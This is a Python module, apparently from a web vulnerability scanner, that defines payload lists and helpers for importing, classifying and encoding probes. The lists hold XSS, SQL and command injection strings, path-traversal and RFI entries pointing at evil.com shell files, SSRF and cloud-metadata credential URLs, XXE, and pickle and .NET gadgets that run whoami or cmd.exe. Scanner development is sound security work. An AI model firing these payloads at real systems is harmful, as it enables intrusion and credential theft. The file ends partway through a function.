import json
import re
from contextlib import contextmanager
from contextvars import ContextVar
from dataclasses import dataclass
from urllib.parse import parse_qsl, quote, urlencode, urlparse, urlunparse


XSS_PAYLOADS = [
    '"><script>alert(1337)</script>',
    "<svg/onload=alert(1337)>",
    "<img src=x onerror=alert(1337)>",
    "'><details open ontoggle=alert(1337)>",
    "<iframe srcdoc='<script>parent.alert(1337)</script>'>",
    "</title><astra-scan-xss data-probe=title>",
    "</textarea><astra-scan-xss data-probe=textarea>",
]

DESERIALIZATION_PAYLOADS = [
    # Java Serialization
    "rO0ABXQANgBhc3RyYXNhY2Fu",
    "rO0ABXQAOiBhc3RyYXNhY2FuOkBkb21haW4uZXhhbXBsZS5UZXN0",
    # PHP Serialization
    'O:8:"stdClass":0:{}',
    'a:1:{i:0;s:11:"astrascan";}',
    'O:10:"Astrascan":1:{s:8:"payload";s:13:"astrascan_xss";}',
    # Python Pickle
    "c__builtin__\neval\n(V'*__import__(\"os\").system(\"whoami\")*'\ntR.",
    "c__builtin__\nexec\n(V'*__import__(\"os\").system(\"id\")*'\ntR.",
    # XML Serialization (XML External Entity)
    '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]><root>&test;</root>',
    '<data><![CDATA[<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><foo>&xxe;</foo>]]></data>',
    # JSON Serialization (unsafe deserialization)
    '{"__class__":"java.util.HashMap","a":{"__class__":"java.lang.Runtime","__value__":{"__class__":"java.lang.ProcessBuilder","__value__":{"command":["ls","-la"]}}}}',
    '{"__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35","MethodName":"Start","ObjectInstance":{"__type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089","StartInfo":{"FileName":"cmd.exe","Arguments":"/c whoami"}}}',
    # Apache Commons Collections
    '{"@type":"java.lang.AutoCloseable","@type":"com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl","_bytecodes":["AAEAAAD/////AQAAAAAAAAAMAgAAAFhTeXN0ZW0uTGVuZ3Ro"],"_name":"a.b","_classpath":[],"_outputProperties":{},"_name":"a.b","_tfactory":{}}"',
    # Ruby Serialization
    "BAhpIVIaiQBmb28iASBfCgRwcmV2aW91cA9wcmVnbHVnaIFOZXh0Bmxpc3gALgAI",
    # C# BinaryFormatter
    "AAEAAAD/////AQAAAAAAAAAMAgAAAFlTeXN0ZW0uV2luZG93cy5Gb3Jtcy5Gb3JtBTIAAAAH/////wNyZAAEAAAAHgAEcHV0AGgAVABpAHQAbABaAEMAbwBtAHAAYQBuAHkAAQBJAEAAdABhAGcAaQAuAGMAbwBtAC4AZQB4AGEAbQBwAGwAZQAuAFMAdABhAGcAZQBdAEIAYQBzAHQAcgB5AGEAYwBhAG4A"
]

HTTP_REQUEST_SMUGGLING_PAYLOADS = [
    # CL.TE (Content-Length vs Transfer-Encoding) smuggling
    "Content-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG",
    "Content-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n\r\n",
    # TE.CL (Transfer-Encoding vs Content-Length) smuggling
    "Transfer-Encoding: chunked\r\nContent-Length: 4\r\n\r\n5c\r\nSMUGGLED\r\n0\r\n\r\n",
    "Transfer-Encoding: chunked\r\nContent-Length: 6\r\n\r\n1\r\nA\r\n0\r\n\r\n",
    # Double Content-Length headers
    "Content-Length: 4\r\nContent-Length: 6\r\n\r\n",
    "Content-Length: 6\r\nContent-Length: 4\r\n\r\n",
    # Double Transfer-Encoding headers
    "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity\r\n\r\n",
    "Transfer-Encoding: identity\r\nTransfer-Encoding: chunked\r\n\r\n",
    # Space/tab in header names (HPP-style)
    "Content-Length : 6\r\n\r\n",
    "Content-Length\t: 6\r\n\r\n",
    # Malformed chunked encoding
    "Transfer-Encoding: chunked\r\n\r\nabc\r\n",
    "Transfer-Encoding: chunked\r\n\r\n0\r\n\r\n\r\n",
    # HTTP/1.0 vs HTTP/1.1 confusion
    "HTTP/1.0\r\nContent-Length: 9\r\n\r\n",
    "HTTP/1.1\r\nContent-Length: 9\r\n\r\n",
]

CLOUD_METADATA_ENDPOINTS = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/meta-data/ami-id",
    "http://169.254.169.254/latest/meta-data/instance-id",
    "http://169.254.169.254/latest/meta-data/instance-type",
    # Azure
    "http://169.254.169.254/metadata/instance?api-version=2020-09-01",
    "http://169.254.169.254/metadata/scheduledevents?api-version=2020-09-01",
    # GCP
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/id",
    "http://metadata.google.internal/computeMetadata/v1/instance/name",
    "http://metadata.google.internal/computeMetadata/v1/instance/zone",
    # Docker/Kubernetes
    "http://localhost:2375/info",
    "http://localhost:2376/info",
    "http://localhost:10250/metrics",
    "http://localhost:10255/metrics",
    # OpenStack
    "http://169.254.169.254/openstack/latest/meta_data.json",
    # Aliyun
    "http://100.100.100.200/latest/meta-data/",
    # DigitalOcean
    "http://169.254.169.254/metadata/v1.json",
]

RFI_PAYLOADS = [
    # Common RFI test payloads
    "http://evil.com/shell.txt",
    "http://evil.com/shell.php",
    "http://evil.com/shell.asp",
    "http://evil.com/shell.aspx",
    "http://evil.com/shell.jsp",
    "http://evil.com/shell.pl",
    "http://evil.com/shell.cgi",
    "http://evil.com/rce.txt",
    "http://evil.com/rce.php",
    "http://evil.com/cmd.txt",
    "http://evil.com/cmd.php",
    # Variations with different encodings
    "http://evil.com/shell.txt%00",
    "http://evil.com/shell.php%00",
    "//evil.com/shell.txt",
    "\\\\evil.com\\shell.txt",
    # Data:// protocol (PHP)
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
    "data:text/plain,<?php phpinfo(); ?>",
]

RFI_PARAMS = {"file", "path", "page", "template", "include", "content", "document", "url", "uri"}

RFI_MARKERS = [
    "<?php",  # PHP opening tag
    "<?=",    # PHP short echo tag
    "phpinfo", # phpinfo() function
    "shell_exec", # shell_exec function
    "system(",   # system function
    "passthru(", # passthru function
    "exec(",     # exec function
    "eval(",     # eval function
    "assert(",   # assert function
    "<!--",      # HTML comment (if remote file contains HTML)
    "<html>",    # HTML tag
    "<?xml",     # XML declaration
]

XPATH_PAYLOADS = [
    "' or '1'='1",
    "' or '1'='1'--",
    "\" or \"1\"=\"1",
    "\" or \"1\"=\"1\"--",
    "' or 1=1--",
    "' or 1=1--",
    "] or '1'='1",
    "] or '1'='1']",
    "//*[//*[contains(name(.), 'x')]]",
    "' and string-length(//*) > 10--",
    "' and substring(name(//*[1]),1,1)='a'--",
    "' or contains(name(//*[1]), 'user')--",
    "') or ('1'='1",
    "')) or (('1'='1",
    "') UNION ('1'='1",
    "1 and 1=0 union select 1,2,3",
    "' extractvalue(1, concat(0x3a, (user())))--",
]

DOM_XSS_PAYLOADS = [
    "javascript:alert(1337)",
    "javasc	ript:alert(1337)",  # Case variation
    "jaVasCript:alert(1337)",
    "javascript&#58;alert(1337)",  # HTML entity
    "javascript&#x3A;alert(1337)",  # Hex entity
    ";alert(1337);",  # For event handlers
    "';alert(1337);'",  # For string contexts
    "\";alert(1337);\"",  # For string contexts
    "</script><script>alert(1337)</script>",  # Script tag breaking
    "<img src=xyz onerror=\"alert(1337)\">",
    "<svg/onload=alert(1337)>",
    "&#1;javascript:alert(1337)",  # Null byte prefix
    "%2524javascript:alert(1337)",  # Double URL encoded
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxMzM3KTwvc2NyaXB0Pg==",  # Base64 encoded script
]

XSS_CONTEXTUAL_PAYLOADS = {
    "html": [
        "<astra-scan-xss data-probe=1337>",
        "<svg><desc>astrascan-xss</desc></svg>",
        "<math><mtext>astrascan-xss</mtext></math>",
    ],
    "attribute": [
        "\" autofocus data-astrascan=\"xss",
        "' autofocus data-astrascan='xss",
        "\" data-astrascan-xss=\"{{probe}}",
    ],
    "script-string": [
        "';\"astrascan-xss\";//",
        "\";\"astrascan-xss\";//",
        "\\\";window.__astraScanXss='probe';//",
    ],
    "url": [
        "javascript:/*astrascan-xss*/void(0)",
        "data:text/plain,astrascan-xss",
    ],
    "template": [
        "{{astrascan-xss}}",
        "${astrascan-xss}",
    ],
}

SQLI_PAYLOADS = [
    ("'", "single-quote error probe"),
    ('"', "double-quote error probe"),
    (")", "parenthesis error probe"),
    ("'))", "nested quote parenthesis error probe"),
    ("' OR '1'='1", "boolean true probe"),
    ("' OR '1'='2", "boolean false probe"),
    ('" OR "1"="1', "boolean true probe"),
    ('" OR "1"="2', "boolean false probe"),
    ("1) OR (1=1", "numeric boolean true probe"),
    ("1) AND (1=2", "numeric boolean false probe"),
    ("1 OR 1=1", "numeric boolean true probe"),
    ("1 AND 1=2", "numeric boolean false probe"),
    ("' AND 'astra'='astra", "string boolean true probe"),
    ("' AND 'astra'='scan", "string boolean false probe"),
    ("' AND SLEEP(5)-- ", "time delay probe"),
    ("'; WAITFOR DELAY '0:0:5'--", "time delay probe"),
    ("'||pg_sleep(5)--", "time delay probe"),
    ("'/**/OR/**/'1'='1", "comment-obfuscated boolean true probe"),
    ("'/**/AND/**/'1'='2", "comment-obfuscated boolean false probe"),
    ("' OR 'astra' LIKE 'astra", "like-operator boolean true probe"),
    ("' AND 'astra' LIKE 'scan", "like-operator boolean false probe"),
    ("`) OR (`1`=`1", "backtick boolean true probe"),
    ("`) AND (`1`=`2", "backtick boolean false probe"),
    ("' UNION SELECT NULL--", "union-shape arity probe"),
    ("') UNION SELECT NULL--", "parenthesized union-shape arity probe"),
]

HTML_PAYLOADS = [
    "<b>astrascan-html</b>",
    "<astra-scan data-probe=\"html\">probe</astra-scan>",
    "<!--astrascan-html-comment-->",
    "<template data-astrascan=\"html\">probe</template>",
    "<style data-astrascan=\"html\">.astra{color:red}</style>",
    "<meta name=\"astrascan-html\" content=\"probe\">",
]

OPEN_REDIRECT_PAYLOADS = [
    "//example.com",
    "https://example.com",
    "///example.com/%2f..",
    "/\\example.com",
    "https://example.com%2f%2e%2e",
    "https://example.com@127.0.0.1/",
    "https://127.0.0.1.example.com/",
    "/%5cexample.com",
    "https:example.com",
]

SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1:80/",
    "http://localhost/",
    "http://[::1]/",
    "http://0.0.0.0/",
    "http://2130706433/",
    "http://0177.0.0.1/",
    "http://127.1/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/latest/api/token",
]

SSTI_PAYLOADS = [
    ("{{7*7}}", "jinja style arithmetic probe", "49"),
    ("${7*7}", "expression arithmetic probe", "49"),
    ("<%= 7*7 %>", "template arithmetic probe", "49"),
    ("#{7*7}", "ruby/el expression arithmetic probe", "49"),
    ("*{7*7}", "spring expression arithmetic probe", "49"),
    ("[[${7*7}]]", "thymeleaf expression arithmetic probe", "49"),
    ("${{7*7}}", "expression wrapper arithmetic probe", "49"),
]

LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..//..//..//..//etc/passwd",
    "%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "..\\..\\..\\..\\Windows\\win.ini",
    "..%5c..%5c..%5c..%5cWindows%5cwin.ini",
    "%2e%2e%5c%2e%2e%5cWindows%5cwin.ini",
    "C:\\Windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php",
    "file:///etc/passwd",
    "../../../../etc/passwd%00",
    "../../../../etc/passwd/",
    "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "..%ef%bc%8f..%ef%bc%8f..%ef%bc%8fetc%ef%bc%8fpasswd",
    "/etc/passwd",
    "/proc/self/environ",
    "/proc/version",
    "C:/Windows/win.ini",
    "\\Windows\\win.ini",
]

COMMAND_INJECTION_PAYLOADS = [
    ("; echo astrascan_cmd_probe", "unix canary output probe"),
    ("&& echo astrascan_cmd_probe", "windows canary output probe"),
    ("| echo astrascan_cmd_probe", "pipe canary output probe"),
    ("; sleep 5", "time delay probe"),
    ("&& timeout 5", "windows time delay probe"),
    ("`echo astrascan_cmd_probe`", "substitution canary output probe"),
    ("$(echo astrascan_cmd_probe)", "subshell canary output probe"),
    ("%0aecho astrascan_cmd_probe", "newline canary output probe"),
    ("& echo astrascan_cmd_probe", "windows ampersand canary output probe"),
]

NOSQL_PAYLOADS = [
    ('{"$ne": null}', "mongodb not-equal operator probe"),
    ('{"$gt": ""}', "mongodb greater-than operator probe"),
    ("[$ne]=1", "bracket operator probe"),
    ('{"$regex": ".*"}', "mongodb regex operator probe"),
    ('{"$exists": true}', "mongodb exists operator probe"),
    ("$ne=1", "flat operator probe"),
    ("where=return true", "where-clause shape probe"),
]

LDAP_PAYLOADS = [
    ("*", "ldap wildcard probe"),
    (")(|(uid=*))", "ldap filter expansion probe"),
    ("*)(uid=*))(|(uid=*", "ldap filter balancing probe"),
    ("admin*", "ldap prefix wildcard probe"),
    ("(|(cn=*)(uid=*))", "ldap broad-or filter probe"),
    ("(&(objectClass=*)(uid=*))", "ldap broad-and filter probe"),
]

HTTP_METHODS_TO_PROBE = ["OPTIONS", "TRACE", "PUT", "DELETE"]

IDOR_NUMERIC_OFFSETS = (-1, 1, 2)

SSRF_PARAMS = {"url", "uri", "dest", "destination", "callback", "feed", "target", "webhook", "proxy", "image", "avatar", "redirect", "next"}
SSRF_MARKERS = ["ami-id", "instance-id", "meta-data", "localhost admin", "internal service"]
HOST_HEADER_MARKERS = ["evil.example", "host-header-poisoned", "x-forwarded-host"]
CSRF_FIELD_HINTS = {"csrf", "token", "_token", "authenticity_token", "__requestverificationtoken"}
SSTI_PARAMS = {"template", "view", "name", "message", "q", "query", "search", "content", "preview", "format", "layout"}
NOSQL_PARAMS = {"q", "query", "filter", "search", "where", "selector", "username", "email", "json", "criteria"}

SESSION_FIXATION_PARAMS = {"sessionid", "jsessionid", "phpsessid", "aspnetsessionid", "session_id", "sid"}

SESSION_FIXATION_PAYLOADS = [
    "ASCIIScanSessionFixationTest123",
    "ASCIIScanSessionFixationTest456",
    "ASCIIScanSessionFixationTest789",
    "fixated_session_value",
    "session_fixation_test_token"
]

SESSION_HIJACKING_PARAMS = {"sessionid", "jsessionid", "phpsessid", "aspnetsessionid", "session_id", "sid", "auth_token", "access_token", "jwt"}

SESSION_HIJACKING_PAYLOADS = [
    "stolen_session_12345",
    "hijacked_jsessionid_67890",
    "compromised_phpsessid_abcdef",
    "session_token_xyz789",
    "jwt_hijacked_token",
    "access_token_stolen",
    "auth_token_compromised"
]

# TLS/SSL configuration test parameters
TLS_TEST_PARAMS = {"tls-test", "ssl-test"}

# TLS/SSL weak configuration indicators
TLS_WEAK_CONFIGURATIONS = [
    # Weak protocols
    "SSLv2",
    "SSLv3",
    "TLSv1",
    "TLSv1.1",

    # Weak cipher suites (examples)
    "NULL",
    " anonymous ",
    "EXPORT",
    "DES",
    "RC4",
    "3DES",

    # Certificate issues (would need actual cert parsing to detect properly)
    "self.signed",
    "expired",
    "not.yet.valid",

    # Other weaknesses
    "insecure renegotiation",
    "heartbleed",
]

# Subdomain enumeration parameters
SUBDOMAIN_ENUM_PARAMS = {"subdomain-test", "domain-test"}

# Common subdomains for enumeration
COMMON_SUBDOMAINS = [
    "www",
    "mail",
    "remote",
    "blog",
    "webmail",
    "server",
    "ns1",
    "ns2",
    "smtp",
    "secure",
    "vpn",
    "mail2",
    "test",
    "dev",
    "staging",
    "shop",
    "ftp",
    "cpanel",
    "whm",
    "autodiscover",
    "autoconfig",
    "monitor",
    "exchange",
    "pop",
    "pop3",
    "imap",
    "imgs",
    "images",
    "beta",
    "api",
    "cdn",
    "static",
    "media",
    "img",
    "picture",
    "pictures",
    "forum",
    "forums",
    "news",
    "videos",
    "support",
    "help",
    "wiki",
    "docs",
    "docs2",
    "git",
    "svn",
    "cvs",
    "mysql",
    "sql",
    "ads",
    "ad",
    "banner",
    "banners",
    "stream",
    "streams",
    "video",
    "podcast",
    "helpdesk",
    "cl",
    "clients",
    "client",
    "directorio",
    "oferta",
    "ofertas",
    "app",
    "apps",
    "m",
    "mobile",
    "ipad",
    "nou",
    "casa",
    "noticias",
    "Descubre",
    "buyuk",
    "destek",
    "haber",
    "tr",
    "transfer",
    "transferencia",
    "traslados",
    "consorcio",
    "lideres",
    "lider",
    "egresados",
    "coalicion",
    "alumnos",
    "estudiantes",
    "empleados",
    "trabajadores",
    "trabajador",
    "locatarios",
    "locatario",
    "parques",
    "zona",
    "zonas",
    "reserva",
    "presupuesto",
    "cajas",
    "informes",
    "incendio",
    "incendios",
    "biblioteca",
    "centros",
    "centro",
    "clinic",
    "consultorio",
    "clinica",
    "clinicas",
    "control",
    "boletin",
    "boletines",
]

# DNS misconfiguration test parameters
DNS_TEST_PARAMS = {"dns-test", "ns-test"}

# DNS record types to test for misconfiguration
DNS_RECORD_TYPES = ["A", "AAAA", "CNAME", "MX", "TXT", "NS", "SOA"]

# Common DNS misconfiguration patterns
DNS_MISCONFIGURATION_PATTERNS = [
    "authors:",  # SPF record with authors mechanism (deprecated)
    "=?utf-8?",  # Encoded SPF (potential misconfiguration)
    "v=spf1 +all",  # Overly permissive SPF
    "v=spf1 ?all",  # Neutral SPF (often misconfigured)
    "v=spf1 ~all",  # Softfail SPF (can be misconfigured)
]

# Business logic test parameters
BUSINESS_LOGIC_PARAMS = {"price", "quantity", "amount", "total", "discount", "coupon", "promo", "credits", "balance", "weight", "age", "count", "number"}

# Business logic test payloads
BUSINESS_LOGIC_PAYLOADS = [
    # Price manipulation
    ("-1", "Negative price test"),
    ("0", "Zero price test"),
    ("0.00", "Zero price decimal test"),
    ("0.01", "Minimal price test"),
    ("999999.99", "Excessive price test"),
    ("1000000", "Very excessive price test"),

    # Quantity manipulation
    ("-1", "Negative quantity test"),
    ("0", "Zero quantity test"),
    ("999", "Excessive quantity test"),
    ("9999", "Very excessive quantity test"),

    # Discount/Coupon manipulation
    ("100", "100% discount test"),
    ("999", "Excessive discount test"),
    ("-50", "Negative discount (surcharge) test"),

    # Bypass attempt patterns
    ("admin", "Admin bypass attempt"),
    ("administrator", "Administrator bypass attempt"),
    ("root", "Root bypass attempt"),
    ("superuser", "Superuser bypass attempt"),

    # Common business logic bypass values
    ("true", "Boolean true bypass"),
    ("false", "Boolean false bypass"),
    ("yes", "Yes bypass"),
    ("no", "No bypass"),
    ("1", "Numeric one bypass"),
    ("0", "Numeric zero bypass"),
]

LDAP_PARAMS = {"user", "username", "uid", "cn", "name", "mail", "email", "search", "filter", "member", "group"}

COMMON_SQL_ERRORS = [
    "sql syntax",
    "mysql",
    "postgresql",
    "sqlite",
    "unclosed quotation mark",
    "odbc",
    "database error",
    "you have an error in your sql syntax",
    "ora-",
    "sqlstate",
    "microsoft ole db",
    "syntax error at or near",
    "unterminated quoted string",
    "near \"'\": syntax error",
    "mariadb",
    "pdoexception",
]

NOSQL_MARKERS = [
    "mongodb",
    "bson",
    "$where",
    "casterror",
    "mongoerror",
    "nosql",
]

LDAP_MARKERS = [
    "ldap",
    "invalid dn syntax",
    "bad search filter",
    "javax.naming",
    "operations error",
]

META_FILE_PATHS = [
    ".git/HEAD",
    ".git/config",
    ".env",
    ".env.local",
    "backup.zip",
    "backup.tar.gz",
    "db.sqlite",
    "database.sqlite",
    "config.php.bak",
    "web.config",
    "WEB-INF/web.xml",
    "server-status",
    "actuator/env",
    "actuator/heapdump",
    "swagger.json",
    "openapi.json",
    "api-docs",
    ".well-known/security.txt",
    ".well-known/openid-configuration",
    ".svn/entries",
    ".hg/hgrc",
    "composer.lock",
    "package-lock.json",
    "yarn.lock",
    "pnpm-lock.yaml",
    "Gemfile.lock",
    "requirements.txt",
    "Pipfile.lock",
    "pom.xml",
    "build.gradle",
    "docker-compose.yml",
    "Dockerfile",
    "phpinfo.php",
    "debug",
    "metrics",
    "actuator/health",
    "actuator/configprops",
    "actuator/mappings",
]

META_FILE_MARKERS = {
    ".git/HEAD": ["ref: refs/heads"],
    ".git/config": ["[core]", "repositoryformatversion"],
    ".env": ["app_key=", "database_url=", "secret_key=", "aws_access_key"],
    ".env.local": ["app_key=", "database_url=", "secret_key=", "aws_access_key"],
    "backup.zip": ["PK"],
    "backup.tar.gz": ["ustar", "application/gzip"],
    "db.sqlite": ["sqlite format 3"],
    "database.sqlite": ["sqlite format 3"],
    "config.php.bak": ["<?php", "db_password", "database"],
    "web.config": ["<configuration", "connectionstrings"],
    "WEB-INF/web.xml": ["<web-app", "servlet"],
    "server-status": ["server status", "apache server status"],
    "actuator/env": ["propertySources", "activeProfiles", "systemProperties"],
    "actuator/heapdump": ["java.lang", "heapdump"],
    "swagger.json": ['"swagger"', '"openapi"', '"paths"'],
    "openapi.json": ['"openapi"', '"paths"'],
    "api-docs": ['"swagger"', '"openapi"', '"paths"'],
    ".well-known/security.txt": ["contact:", "expires:"],
    ".well-known/openid-configuration": ["issuer", "jwks_uri", "authorization_endpoint"],
    ".svn/entries": ["dir", "svn", "committed-rev"],
    ".hg/hgrc": ["[paths]", "default ="],
    "composer.lock": ['"packages"', '"content-hash"'],
    "package-lock.json": ["\"lockfileVersion\"", "\"packages\""],
    "yarn.lock": ["__metadata", "integrity"],
    "pnpm-lock.yaml": ["lockfileVersion", "dependencies:"],
    "Gemfile.lock": ["GEM", "DEPENDENCIES"],
    "requirements.txt": ["==", ">=", "django", "flask", "fastapi"],
    "Pipfile.lock": ['"_meta"', '"default"'],
    "pom.xml": ["<project", "<dependencies"],
    "build.gradle": ["plugins {", "dependencies {"],
    "docker-compose.yml": ["services:", "version:"],
    "Dockerfile": ["FROM ", "RUN ", "COPY "],
    "phpinfo.php": ["php version", "phpinfo()"],
    "debug": ["debug", "traceback", "stack"],
    "metrics": ["http_requests", "process_", "# HELP"],
    "actuator/health": ['"status"', "UP"],
    "actuator/configprops": ["contexts", "beans", "properties"],
    "actuator/mappings": ["handler", "predicate", "dispatcherServlets"],
}


@dataclass
class PayloadProbe:
    family: str
    payload: str
    note: str
    destructive: bool = False
    target_params: set[str] | None = None
    source: str = "astra-curated"


CUSTOM_PAYLOAD_CONTEXT: ContextVar[tuple[PayloadProbe, ...]] = ContextVar("custom_payload_context", default=())
PAYLOAD_FAMILY_ALIASES = {
    "xss": "xss",
    "cross-site-scripting": "xss",
    "html-injection": "html-injection",
    "html": "html-injection",
    "sqli": "sqli",
    "sql": "sqli",
    "sql-injection": "sqli",
    "lfi": "lfi",
    "rfi": "rfi",
    "path-traversal": "lfi",
    "traversal": "lfi",
    "cmdi": "command-injection",
    "command-injection": "command-injection",
    "command": "command-injection",
    "ssrf": "ssrf",
    "ssti": "ssti",
    "nosql": "nosql-injection",
    "nosql-injection": "nosql-injection",
    "ldap": "ldap-injection",
    "ldap-injection": "ldap-injection",
    "open-redirect": "open-redirect",
    "redirect": "open-redirect",
    "meta-file": "meta-file",
    "metadata": "meta-file",
    "metafile": "meta-file",
}
MAX_CUSTOM_PAYLOAD_BYTES = 250_000


@contextmanager
def custom_payload_scope(probes: list[PayloadProbe]):
    token = CUSTOM_PAYLOAD_CONTEXT.set(tuple(dedupe_probes(probes)))
    try:
        yield
    finally:
        CUSTOM_PAYLOAD_CONTEXT.reset(token)


def import_custom_payloads(files: list[dict] | None) -> tuple[list[PayloadProbe], list[dict[str, object]]]:
    probes: list[PayloadProbe] = []
    summaries: list[dict[str, object]] = []
    for file_index, file_row in enumerate(files or [], start=1):
        filename = str(file_row.get("filename") or f"payloads-{file_index}.txt")
        content = str(file_row.get("content") or "")
        if not content:
            summaries.append({"filename": filename, "accepted": 0, "families": [], "error": "empty payload file"})
            continue
        if len(content.encode("utf-8", "ignore")) > MAX_CUSTOM_PAYLOAD_BYTES:
            content = content.encode("utf-8", "ignore")[:MAX_CUSTOM_PAYLOAD_BYTES].decode("utf-8", "ignore")
        parsed_rows = _payload_rows_from_content(content)
        accepted = 0
        families: set[str] = set()
        for payload, declared_family in parsed_rows:
            payload = payload.strip()
            if not payload or payload.startswith("#") or len(payload) > 2048:
                continue
            family = _normalize_family(declared_family) or infer_payload_family(filename, payload)
            if not family:
                continue
            probes.append(PayloadProbe(family, payload, f"custom imported payload from {filename}", _is_time_probe(payload), source=f"custom:{filename}"))
            accepted += 1
            families.add(family)
        summaries.append({"filename": filename, "accepted": accepted, "families": sorted(families)})
    return dedupe_probes(probes), summaries


def infer_payload_family(filename: str, payload: str) -> str | None:
    name = re.sub(r"[^a-z0-9]+", "-", filename.lower())
    for alias, family in PAYLOAD_FAMILY_ALIASES.items():
        if alias in name:
            return family
    lower = payload.lower()
    if any(token in lower for token in ("<script", "onerror=", "onload=", "javascript:", "<svg", "alert(")):
        return "xss"
    if any(token in lower for token in ("<b>", "<iframe", "<template", "<meta ", "<style", "<astra-")):
        return "html-injection"
    if any(token in lower for token in (" union select ", " or 1=1", " or '1'='1", "sleep(", "waitfor delay", "pg_sleep", "sql")):
        return "sqli"
    if any(token in lower for token in ("../", "..\\", "etc/passwd", "win.ini", "php://filter", "file:///")):
        return "lfi"
    if any(token in lower for token in ("; echo ", "&& echo ", "| echo ", "$(echo", "`echo", "sleep 5", "timeout 5")):
        return "command-injection"
    if lower.startswith(("http://", "https://")) and any(token in lower for token in ("169.254.169.254", "127.0.0.1", "localhost", "metadata.google.internal", "[::1]")):
        return "ssrf"
    if any(token in payload for token in ("{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "*{7*7}")):
        return "ssti"
    if any(token in lower for token in ('"$ne"', '"$gt"', "$ne=", "$regex", "$exists", "where=return")):
        return "nosql-injection"
    if any(token in lower for token in (")(|", "uid=*", "objectclass=*", "cn=*")):
        return "ldap-injection"
    if lower in {path.lower() for path in META_FILE_PATHS} or lower.startswith((".git/", ".svn/", ".hg/", ".well-known/")):
        return "meta-file"
    return None


def _payload_rows_from_content(content: str) -> list[tuple[str, str | None]]:
    text = content.lstrip("﻿")
    rows: list[tuple[str, str | None]] = []
    try:
        parsed = json.loads(text)
    except Exception:
        parsed = None
    if isinstance(parsed, list):
        for item in parsed:
            if isinstance(item, str):
                rows.append((item, None))
            elif isinstance(item, dict):
                rows.append((str(item.get("payload") or item.get("value") or ""), str(item.get("family") or item.get("type") or "") or None))
        return rows
    if isinstance(parsed, dict):
        for key, value in parsed.items():
            family = _normalize_family(str(key))
            values = value if isinstance(value, list) else [value]
            for item in values:
                if isinstance(item, dict):
                    rows.append((str(item.get("payload") or item.get("value") or ""), family or str(item.get("family") or "") or None))
                else:
                    rows.append((str(item), family))
        return rows
    for line in text.splitlines():
        clean = line.strip()
        if not clean or clean.startswith("#"):
            continue
        if "," in clean:
            left, right = clean.split(",", 1)
            family = _normalize_family(left)
            if family:
                rows.append((right.strip(), family))
                continue
        if "\t" in clean:
            left, right = clean.split("\t", 1)
            family = _normalize_family(left)
            if family:
                rows.append((right.strip(), family))
                continue
        rows.append((clean, None))
    return rows


def _normalize_family(value: str | None) -> str | None:
    normalized = re.sub(r"[^a-z0-9]+", "-", str(value or "").lower()).strip("-")
    return PAYLOAD_FAMILY_ALIASES.get(normalized)


def _is_time_probe(payload: str) -> bool:
    lower = payload.lower()
    return any(token in lower for token in ("sleep", "waitfor delay", "pg_sleep", "timeout"))


def safe_active_payloads() -> list[PayloadProbe]:
    """Return the scanner's curated, bounded active probes."""
    probes: list[PayloadProbe] = []
    probes.extend(PayloadProbe("xss", payload, "reflected script-context canary") for payload in XSS_PAYLOADS)
    probes.extend(PayloadProbe("sqli", payload, note, "time delay" in note) for payload, note in SQLI_PAYLOADS)
    probes.extend(PayloadProbe("html-injection", payload, "markup reflection canary") for payload in HTML_PAYLOADS)
    probes.extend(PayloadProbe("open-redirect", payload, "external redirect canary") for payload in OPEN_REDIRECT_PAYLOADS)
    probes.extend(PayloadProbe("ssrf", payload, "internal fetch indicator probe", False, SSRF_PARAMS) for payload in SSRF_PAYLOADS)
    probes.extend(PayloadProbe("ssti", payload, note, False, SSTI_PARAMS) for payload, note, _ in SSTI_PAYLOADS)
    probes.extend(PayloadProbe("lfi", payload, "file path traversal canary") for payload in LFI_PAYLOADS)
    probes.extend(PayloadProbe("command-injection", payload, note, "delay" in note) for payload, note in COMMAND_INJECTION_PAYLOADS)
    probes.extend(PayloadProbe("nosql-injection", payload, note, False, NOSQL_PARAMS) for payload, note in NOSQL_PAYLOADS)
    probes.extend(PayloadProbe("ldap-injection", payload, note, False, LDAP_PARAMS) for payload, note in LDAP_PAYLOADS)
    probes.extend(PayloadProbe("meta-file", payload, "sensitive metadata file exposure probe", False, source="owasp-wstg-info-disclosure") for payload in META_FILE_PATHS)
    return probes


def encoded_variants(payload: str) -> list[str]:
    """Build bounded encoding variants for parser differential checks."""
    encoded = quote(payload, safe="")
    variants = [payload, encoded]
    if encoded != payload:
        variants.append(quote(encoded, safe=""))
    if "/" in payload or "\\" in payload:
        variants.extend(
            [
                payload.replace("../", "..;/").replace("..\\", "..;\\"),
                payload.replace("/", "%2f").replace("\\", "%5c"),
                payload.replace("/", "%252f").replace("\\", "%255c"),
            ]
        )
    if "'" in payload or '"' in payload or "<" in payload or ">" in payload:
        variants.append(payload.replace("'", "%27").replace('"', "%22").replace("<", "%3c").replace(">", "%3e"))
    if " " in payload:
